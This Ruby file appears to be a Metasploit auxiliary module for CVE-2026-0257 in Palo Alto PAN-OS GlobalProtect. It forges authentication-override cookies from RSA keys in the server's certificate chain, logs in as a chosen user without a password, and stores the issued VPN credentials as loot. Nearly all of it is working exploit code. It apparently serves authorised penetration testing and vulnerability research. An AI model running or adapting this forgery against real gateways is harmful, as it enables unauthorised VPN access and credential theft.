# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'rex/proto/global_protect'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report
  prepend Msf::Exploit::Remote::AutoCheck

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Palo Alto Networks PAN-OS GlobalProtect Authentication Cookie Forgery',
        'Description' => %q{
          This module forges legacy GlobalProtect authentication-override cookies
          using RSA public keys exposed by the HTTPS certificate chain. A portal
          or gateway that accepts these cookies and uses one of those keys can
          issue VPN connection credentials without the user's password. The
          module verifies the authenticated response and saves the issued
          connection material. A gateway login can replace an existing VPN
          registration for the same identity. It does not establish a VPN tunnel.

          PAN-OS 10.2, 11.1, 11.2 and 12.1 have branch-specific fixes. Effective
          exposure also depends on the cookie certificate and legacy-cookie
          settings. See the vendor advisory for the full release matrix.
        },
        'Author' => [
          'Palo Alto Networks', # Vulnerability discovery
          'sfewer-r7', # Public research and proof of concept
          'bwatters-r7' # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-0257'],
          ['URL', 'https://security.paloaltonetworks.com/CVE-2026-0257'],
          ['URL', 'https://github.com/sfewer-r7/CVE-2026-0257']
        ],
        'DisclosureDate' => '2026-05-13',
        'DefaultOptions' => {
          'RPORT' => 443,
          'SSL' => true,
          'HTTP::Auth' => 'none'
        },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [IOC_IN_LOGS, ACCOUNT_LOCKOUTS],
          'Reliability' => [REPEATABLE_SESSION]
        }
      )
    )

    register_options([
      OptString.new('TARGETURI', [true, 'Base path to GlobalProtect', '/']),
      OptString.new('USERNAME', [true, 'An identity permitted to use GlobalProtect']),
      OptEnum.new('CONTEXT', [true, 'Authentication contexts to test', 'gateway', %w[gateway portal both]])
    ])
    register_advanced_options([
      OptString.new('CookieDomain', [false, 'Authentication domain inside the forged cookie', '']),
      OptEnum.new('ClientOS', [true, 'Operating system inside the cookie and login request', 'Windows', %w[Windows Mac Linux]]),
      OptString.new('ComputerName', [false, 'Client computer name; randomly generated when unset']),
      OptString.new('HostID', [false, 'GlobalProtect client host identifier', '']),
      OptAddress.new('ClientIP', [true, 'Client IP address inside the forged cookie', '0.0.0.0'])
    ])
  end

  def check
    result = attempt_bypass
    if result[:status] == :success
      @checked_bypass = { key: bypass_key, at: Time.now, result: result }
      return Exploit::CheckCode::Vulnerable(result[:reason])
    end

    @checked_bypass = nil
    return Exploit::CheckCode::Unsupported(result[:reason]) if result[:status] == :bad_config

    Exploit::CheckCode::Unknown(result[:reason])
  end

  def run
    cached = @checked_bypass
    @checked_bypass = nil
    result = if cached && cached[:key] == bypass_key && Time.now - cached[:at] < 30
               cached[:result]
             else
               attempt_bypass
             end
    case result[:status]
    when :bad_config
      fail_with(Failure::BadConfig, result[:reason])
    when :unreachable
      fail_with(Failure::Unreachable, result[:reason])
    when :rejected
      fail_with(Failure::NoAccess, result[:reason])
    when :success
      # The successful result contains the verified connection credentials.
    else
      fail_with(Failure::UnexpectedReply, result[:reason])
    end

    result[:logins].each do |login|
      proof = "GlobalProtect #{login[:context]} issued authenticated connection material for #{login[:connection][:user]} using certificate SHA-256 #{login[:fingerprint]}"
      report_vuln(host: rhost, port: rport, proto: 'tcp', name: name, refs: references, info: proof)
      credential_data = {
        address: rhost, port: rport, protocol: 'tcp', service_name: 'https',
        origin_type: :service, module_fullname: fullname, workspace_id: myworkspace_id,
        username: login[:connection][:user], private_type: :password
      }
      create_credential_and_login(
        credential_data.merge(private_data: login[:cookie], status: Metasploit::Model::Login::Status::SUCCESSFUL, proof: proof)
      )
      issued_cookie = login[:connection][:authcookie] || login[:connection][:portal_userauthcookie]
      if issued_cookie.present? && issued_cookie != login[:cookie]
        create_credential_and_login(
          credential_data.merge(private_data: issued_cookie, status: Metasploit::Model::Login::Status::UNTRIED, proof: "#{proof}; issued cookie has not been used to establish a VPN tunnel")
        )
      end
      path = store_loot('panos.globalprotect.connection', 'application/json', rhost, JSON.pretty_generate(login), 'globalprotect.json', proof)
      print_good("#{login[:context].capitalize} accepted the forged cookie for #{login[:connection][:user]}")
      print_good("Connection material saved to #{path}")
    end
  end

  def bypass_key
    [rhost, rport, ssl, vhost, target_uri.path, client_computer, *%w[USERNAME CONTEXT CookieDomain ClientOS HostID ClientIP SSLServerNameIndication].map { |option| datastore[option] }]
  end

  def client_computer
    datastore['ComputerName'].presence || (@client_computer ||= Faker::Internet.domain_word)
  end

  def login_response(context, cookie)
    path = context == 'portal' ? %w[global-protect getconfig.esp] : %w[ssl-vpn login.esp]
    send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, *path),
      'vars_post' => Rex::Proto::GlobalProtect.login_parameters(
        server: vhost, username: datastore['USERNAME'], cookie: cookie, context: context,
        client_os: datastore['ClientOS'], host_id: datastore['HostID'].to_s, computer: client_computer
      )
    )
  end

  def connection_material(response, context)
    return unless response&.code == 200

    connection = if context == 'portal'
                   Rex::Proto::GlobalProtect.parse_portal_response(response.get_xml_document, username: datastore['USERNAME'])
                 else
                   Rex::Proto::GlobalProtect.parse_login_response(response.get_xml_document, username: datastore['USERNAME'])
                 end
    # PAN-OS binds the issued token to this name. An empty or changed name
    # fails OpenConnect's subsequent HIP check even when getconfig succeeds.
    connection&.merge(computer: client_computer)
  end

  def listener_certificates
    http = connect
    socket = http.connect(datastore['HttpClientTimeout'] || 20)
    certificates = socket.respond_to?(:peer_cert_chain) ? Array(socket.peer_cert_chain) : []
    certificates.unshift(socket.peer_cert) if socket.respond_to?(:peer_cert) && socket.peer_cert
    certificates.compact.uniq(&:to_der)
  ensure
    disconnect(http) if http
  end

  def attempt_bypass
    return { status: :bad_config, reason: 'GlobalProtect cookie forgery requires SSL' } unless ssl
    return { status: :bad_config, reason: 'Set USERNAME to an identity permitted by GlobalProtect' } if datastore['USERNAME'].blank?
    if datastore['HTTP::Auth'] == Msf::Exploit::Remote::AuthOption::KERBEROS
      return { status: :bad_config, reason: 'Set HTTP::Auth to none; GlobalProtect cookie authentication does not use HTTP Kerberos' }
    end

    certificates = listener_certificates.select { |certificate| certificate.public_key.is_a?(OpenSSL::PKey::RSA) }.uniq { |certificate| certificate.public_key.to_der }
    return { status: :rejected, reason: 'The HTTPS listener did not expose any RSA certificate keys' } if certificates.empty?

    contexts = datastore['CONTEXT'] == 'both' ? %w[gateway portal] : [datastore['CONTEXT']]
    results = contexts.map { |context| attempt_context(context, certificates) }
    logins = results.filter_map { |result| result[:login] }
    unless logins.empty?
      report_service(host: rhost, port: rport, proto: 'tcp', name: 'https', info: 'PAN-OS GlobalProtect')
      return { status: :success, reason: "GlobalProtect accepted a forged cookie for #{datastore['USERNAME']} (#{logins.map { |login| login[:context] }.join(', ')})", logins: logins }
    end

    results.find { |result| result[:status] != :rejected } ||
      { status: :rejected, reason: 'No exposed certificate produced authenticated connection material; verify USERNAME, the cookie certificate, and authentication-override settings' }
  rescue ArgumentError, OpenSSL::PKey::PKeyError => e
    elog('GlobalProtect cookie construction failed', error: e)
    { status: :bad_config, reason: "GlobalProtect cookie construction failed: #{e.message}" }
  rescue Rex::ConnectionError, OpenSSL::SSL::SSLError, IOError, Errno::ECONNRESET, Errno::EPIPE, Timeout::Error => e
    elog('GlobalProtect authentication request failed', error: e)
    { status: :unreachable, reason: "GlobalProtect authentication request failed: #{e.message}" }
  end

  def attempt_context(context, certificates)
    control = login_response(context, '')
    return { status: :unreachable, reason: "The #{context} login control did not receive a response" } unless control
    if connection_material(control, context)
      return { status: :unexpected, reason: "The #{context} accepted the empty-cookie control; cookie forgery cannot be established" }
    end

    certificates.each do |certificate|
      fingerprint = OpenSSL::Digest::SHA256.hexdigest(certificate.to_der)
      vprint_status("Trying #{context} with certificate SHA-256 #{fingerprint}")
      cookie = Rex::Proto::GlobalProtect.forge_auth_cookie(
        public_key: certificate.public_key, username: datastore['USERNAME'],
        domain: datastore['CookieDomain'].to_s, client_os: datastore['ClientOS'],
        host_id: datastore['HostID'].to_s, client_ip: datastore['ClientIP']
      )
      response = login_response(context, cookie)
      return { status: :unreachable, reason: "The #{context} cookie login did not receive a response" } unless response

      connection = connection_material(response, context)
      unless connection
        vprint_status("The #{context} did not issue authenticated connection material (HTTP #{response.code})")
        next
      end

      return { status: :success, login: { context: context, fingerprint: fingerprint, cookie: cookie, connection: connection } }
    end

    { status: :rejected, reason: "The #{context} did not accept a forged cookie" }
  rescue ArgumentError, OpenSSL::PKey::PKeyError => e
    elog("GlobalProtect #{context} cookie construction failed", error: e)
    { status: :bad_config, reason: "GlobalProtect #{context} cookie construction failed: #{e.message}" }
  rescue Rex::ConnectionError, OpenSSL::SSL::SSLError, IOError, Errno::ECONNRESET, Errno::EPIPE, Timeout::Error => e
    elog("GlobalProtect #{context} authentication request failed", error: e)
    { status: :unreachable, reason: "GlobalProtect #{context} authentication request failed: #{e.message}" }
  end

end
